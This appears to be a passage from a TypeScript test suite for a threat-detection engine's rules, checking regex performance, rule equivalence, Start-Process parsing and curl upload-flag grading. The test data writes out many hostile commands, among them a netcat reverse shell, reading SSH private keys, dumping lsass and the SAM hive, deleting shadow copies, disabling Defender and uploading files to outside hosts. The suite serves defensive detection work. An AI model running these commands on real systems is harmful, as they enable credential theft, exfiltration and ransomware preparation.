    expect(expectLinearScan(`${prog} rule`, run, 1000)).toBe(false);
  });
});

// A command line comes from evidence, so an attacker chooses how often a program name is repeated on it.
describe("tradecraftRules — a long command line is read in linear time (#4227)", () => {
  const rulesFor = (cmd: string) => TRADECRAFT_RULES.filter((rule) => rule.re.test(cmd));

  it.each([
    ["the shadow-copy rule", "vssadmin delete shadows", "vssadmin"],
    ["the boot-settings rule", "bcdedit /set recoveryenabled no", "bcdedit"],
    ["the backup rule", "wbadmin delete catalog", "wbadmin"],
  ])("%s, with the program name repeated", (label, match, word) => {
    const rules = rulesFor(match);
    expect(rules).toHaveLength(1);
    for (const gap of [" ", "\r"]) {
      const run = (n: number) => tradecraftSignal("", `${word}${gap}`.repeat(n), rules);
      expect(expectLinearScan(label, run, 500)).toBeNull();
    }
  });

  // Many services stopped on one line is ordinary ransomware preparation, and has three parts to find.
  it.each([
    ["net stop", 'net stop "SvcA1" /y & '],
    ["sc config", "sc config SvcA1 start= disabled & "],
  ])("the Defender service rule, on a chain of `%s`", (label, link) => {
    const rules = rulesFor("net stop WinDefend");
    expect(rules).toHaveLength(1);
    const run = (n: number) => tradecraftSignal("", link.repeat(n), rules);
    expect(expectLinearScan(label, run, 40)).toBeNull();
  });
});

// The rules are tested in a converted form (onePassRegex.ts). It must match exactly what the pattern as
// written matches. A new rule with an open run needs a command here that it matches.
describe("tradecraftRules — the converted rules match what the written ones match (#4227)", () => {
  const COMMANDS = [
    "Set-MpPreference -DisableRealtimeMonitoring 1 -MapsReporting 0 -ExclusionPath C:\\Temp",
    "Add-MpPreference -ExclusionProcess a.exe",
    "Uninstall-WindowsFeature -Name Windows-Defender",
    "net.exe stop WinDefend & sc config Sense start= disabled",
    "TamperProtection /d 0 & RunAsPPL /d 0 & DisableRestrictedAdmin /d 0",
    "SystemSettingsAdminFlows.exe Defender 1",
    "reg add HKLM\\SYSTEM\\Services\\mpssvc /v Start /d 4 & reg add HKCU\\Example\\Run",
    "UseLogonCredential /d 1 & EnableLUA /d 0 & ConsentPromptBehaviorAdmin /d 0",
    "msiexec.exe /quiet /i https://example.com/a.msi",
    "curl -T a.zip https://example.com/x | sudo bash",
    "nxc smb 192.0.2.1 -M lsassy --ntds --sam",
    "esentutl.exe /y /vss C:\\Windows\\ntds.dit & ntdsutil ac i ntds ifm",
    "reg.exe save HKLM\\SAM a.hiv & reg save HKLM\\x \\sam",
    "psql -c SELECT from credentials",
    "wbadmin.exe start backup -include:C:\\ntds.dit & wbadmin delete catalog",
    "robocopy C:\\Example \\Cookies & copy a \\Login Data",
    "sc.exe create SvcA1 binPath= C:\\ProgramData\\a.exe & sc create SvcB2 binpath=C:\\Temp\\b.dll",
    '"net1.exe" group "Domain Admins" user01 /add',
    "qemu-system-x86_64.exe -nic user,hostfwd=tcp::2222-:22",
    "vssadmin.exe delete shadows & vssadmin resize shadowstorage",
    "wmic.exe shadowcopy delete & Win32_ShadowCopy | Remove-WmiObject",
    "bcdedit.exe /set recoveryenabled no & bcdedit /set safeboot & bootcfg safeboot",
    "Get-VM | Stop-VM",
    "a.exe --encrypt x --path C:\\ & a.exe --path C:\\ --enc",
    "net stop VeeamBackupSvc & taskkill /f /im sqlservr.exe",
    "wmic.exe /node:192.0.2.1 process call create a.exe",
    "psexec.exe @hosts.txt & ssh.exe -R 1:2:3 & ssh -D 1080 & plink -R 1 & portfwd -R 1",
    "nc.exe 192.0.2.1 443 -e /bin/sh & nc 192.0.2.1 -e cmd.exe",
    "rclone.exe copy C:\\Example mega:x & restic backup -r rest:http://192.0.2.1",
    "rar.exe a -ep1 a.rar",
    "Invoke-RestMethod https://example.com/_bulk -Method Post -Body x -InFile a",
    "ftp.exe -s:a.txt & bitsadmin.exe /transfer x /upload https://example.com",
    "anydesk.exe --silent --set-password",
    "Add-Type -MemberDefinition x -Name AdjPriv",
    "rm -rf a.tgz ~/.bash_history",
    "echo x >\n.bash_history ; ln -s /dev/null ~/.zsh_history",
    "cat /srv/app/.env /root/.ssh/id_rsa",
    "tar czf a.tgz /tmp/x dump.sql",
    "rundll32 comsvcs.dll, MiniDump 1 a.dmp & procdump -ma lsass",
    "certutil.exe -f -urlcache https://example.com/a",
  ];
  const JOINS = [
    " ",
    " ",
    " ",
    " ",
    "  ",
    "",
    "\n",
    "\r",
    "\r\n",
    "\u2028",
    "\u2029",
    ' "',
    "' ",
    ";",
    "|",
    ">",
  ];

  // mulberry32: the same texts on every run.
  const random = (seed: number) => () => {
    seed = (seed + 0x6d2b79f5) | 0;
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };

  // One to three commands, their words dropped, repeated, moved and joined by spaces, line ends or
  // punctuation.
  const mixedTexts = (count: number): string[] => {
    const next = random(4227);
    const pick = <T>(from: readonly T[]): T => from[Math.floor(next() * from.length)];
    return Array.from({ length: count }, (_, i) => {
      const extra = Array.from({ length: Math.floor(next() * 3) }, () => pick(COMMANDS));
      const words = [COMMANDS[i % COMMANDS.length], ...extra].flatMap((cmd) => cmd.split(" "));
      const mixed = words.flatMap((word) => {
        const roll = next();
        if (roll < 0.06) return [];
        if (roll < 0.14) return [word, word];
        return roll < 0.24 ? [pick(words), word] : [word];
      });
      const lineEnds = next() < 0.5;
      return mixed
        .map((word) => {
          const join = next() < 0.8 ? " " : pick(JOINS);
          return word + (lineEnds || !/[\n\r\u2028\u2029]/.test(join) ? join : " ");
        })
        .join("");
    });
  };

  it("on commands with their words dropped, repeated, moved and split over lines", () => {
    const pairs = [
      ...TRADECRAFT_RULES.map((rule) => ({ written: rule.re, converted: onePassRegex(rule.re) })),
      { written: STRONG_CMD_WRITTEN, converted: STRONG_CMD },
      {
        written: { test: (t: string) => SUSP_CMD_WRITTEN.test(t) || webUploadPattern().test(t) },
        converted: SUSP_CMD,
      },
    ].filter(({ written, converted }) => converted !== written);
    expect(pairs.length).toBeGreaterThan(50);

    const texts = mixedTexts(4000);
    for (const { written, converted } of pairs) {
      const matched = texts.filter((text) => written.test(text));
      expect(matched.length, `add a command that ${written} matches`).toBeGreaterThan(20);
      expect(matched.length, `${written} matches every text`).toBeLessThan(texts.length);
      const differs = texts.find((text) => written.test(text) !== converted.test(text));
      expect(differs, String(written)).toBeUndefined();
    }
  });
});

// The command that Start-Process runs is graded as the plain command is, however the script writes its
// arguments (#4226).
describe("tradecraftRules — any command started through Start-Process (#4226)", () => {
  const forms = (prog: string, words: string[]): string[] => {
    const quoted = words.map((w) => `'${w}'`);
    return [
      `Start-Process ${prog} -ArgumentList '${words.join(" ")}'`,
      `Start-Process ${prog}.exe -ArgumentList ${quoted.join(",")}`,
      `Start-Process ${prog} -Wait -ArgumentList ${words.join(",")}`,
      `Start-Process ${prog}.exe -ArgumentList @(\n  ${quoted.join("\n  ")}\n)`,
      `Start-Process ${prog}.exe \`\r\n  -ArgumentList '${words.join(" ")}'`,
      `Start-Process -ArgumentList ${quoted.join(",")} -FilePath ${prog}.exe -Wait`,
      `saps ${prog} '${words.join(" ")}'`,
    ];
  };

  it.each([
    ["wbadmin", ["delete", "catalog", "-quiet"], "strong", "T1490"],
    ["wbadmin", ["delete", "systemstatebackup"], "strong", "T1490"],
    ["bcdedit", ["/set", "bootstatuspolicy", "ignoreallfailures"], "strong", "T1490"],
    ["wmic", ["shadowcopy", "delete"], "strong", "T1490"],
    ["vssadmin", ["resize", "shadowstorage", "/maxsize=401MB"], "strong", "T1490"],
    ["wevtutil", ["cl", "Security"], "strong", "T1070.001"],
    ["fsutil", ["usn", "deletejournal", "/d", "C:"], "strong", "T1070"],
    ["sc", ["stop", "WinDefend"], "strong", "T1562.001"],
    ["net", ["localgroup", "administrators", "bob", "/add"], "strong", "T1098.007"],
    ["net", ["stop", "MSSQLSERVER"], "weak", "T1489"],
    ["cmdkey", ["/list"], "weak", "T1555"],
  ])("grades %s %j %s with %s", (prog, words, weight, id) => {
    for (const cmd of forms(prog, words)) expect(sig(cmd), cmd).toEqual({ weight, mitre: [id] });
  });

  it("gives an ordinary command in the same forms no grade", () => {
    for (const [prog, words] of [
      ["net", ["stop", "spooler"]],
      ["net", ["start", "MSSQLSERVER"]],
      ["wbadmin", ["get", "versions"]],
      ["cmdkey", ["/delete:fs01.example.test"]],
      ["msiexec", ["/i", "C:\\Temp\\app.msi", "/quiet"]],
    ] as [string, string[]][])
      for (const cmd of forms(prog, words)) expect(sig(cmd), cmd).toBeNull();
  });

  it("does not join two commands", () => {
    for (const cmd of [
      "Start-Process wbadmin -ArgumentList 'get','versions'; Write-Host 'delete','catalog'",
      "Start-Process net -ArgumentList 'stop'\nGet-Service MSSQLSERVER",
      "Start-Process cmdkey -Wait\nGet-ChildItem /list",
    ])
      expect(sig(cmd), cmd).toBeNull();
  });
});

// #4282: the upload rule reads the short flags by their case, so `curl -f` is not `curl -F`.
describe("web client upload flags (#4282)", () => {
  const URL = "http://192.0.2.5/u";
  const graders: [string, (cmd: string) => boolean][] = [
    ["tradecraft table", (cmd) => tradecraftSignal("", cmd)?.mitre.includes("T1041") ?? false],
    ["suspicious command", (cmd) => SUSP_CMD.test(cmd)],
    ["ATT&CK tag", (cmd) => reconTechniques("", cmd).includes("T1041")],
  ];

  it.each([
    `curl -F file=@x ${URL}`,
    `curl -F "file=@x" ${URL}`,
    `curl -F 'file=@x;type=text/plain' ${URL}`,
    `curl -F"file=@x" ${URL}`,
    `curl -Ffile=@x ${URL}`,
    `curl -F \\"file=@x\\" ${URL}`,
    `curl -F "$form" ${URL}`,
    `curl -F "my file=@x" ${URL}`,
    `curl -sF file=@x ${URL}`,
    `curl -fsSF file=@x ${URL}`,
    `CURL.EXE -F file=<x ${URL}`,
    `curl --form file=@x ${URL}`,
    `curl -T x ${URL}`,
    `curl -T - ${URL}`,
    `curl -sST "$f" ${URL}`,
    `curl --upload-file x ${URL}`,
    `curl --data-binary @x ${URL}`,
    `curl -d @x ${URL}`,
    // A file may be named with a number: only wget reads "-T <number>" as a timeout.
    `curl -T 123 ${URL}`,
    `curl -sT 123 ${URL}`,
    `/usr/bin/curl -T 5 ${URL}`,
    `curl.exe -T 1.5 ${URL}`,
    `sudo curl -T 123 ${URL}`,
    `curl -T 123 ${URL}/wget`,
    `wget -T 5 ${URL} && curl -T 123 ${URL}`,
    `curl -T 123 ${URL} | wget -i -`,
  ])("reports an upload: %s", (cmd) => {
    for (const [name, grades] of graders) expect(grades(cmd), name).toBe(true);
  });

  it.each([
    "curl -f http://localhost/health || exit 1",
    `curl -f ${URL}`,
    `curl -f "${URL}?a=b"`,
    'curl -f "$URL"',
    `curl -fsSL ${URL}`,
    `curl -sf ${URL}`,
    `curl -o x ${URL}`,
    `curl -oFILE.tgz ${URL}`,
    `curl -s ${URL} | grep -F ok`,
    `curl ${URL} -OutFile x`,
    `curl ${URL} -TimeoutSec 5`,
    `wget -T 5 ${URL}`,
    `/usr/bin/wget -T 30 ${URL}`,
    `WGET.EXE -T 5 ${URL}`,
    `sudo wget -T 5 ${URL}`,
    `wget -T 5 ${URL}/curl`,
    `curl -s ${URL} && wget -T 5 ${URL}`,
    `wget -T 5 ${URL}; curl -f ${URL}`,
    `wget -t 3 ${URL}`,
    `wget -qO- ${URL}`,
  ])("reports no upload: %s", (cmd) => {
    for (const [name, grades] of graders) expect(grades(cmd), name).toBe(false);
  });
});
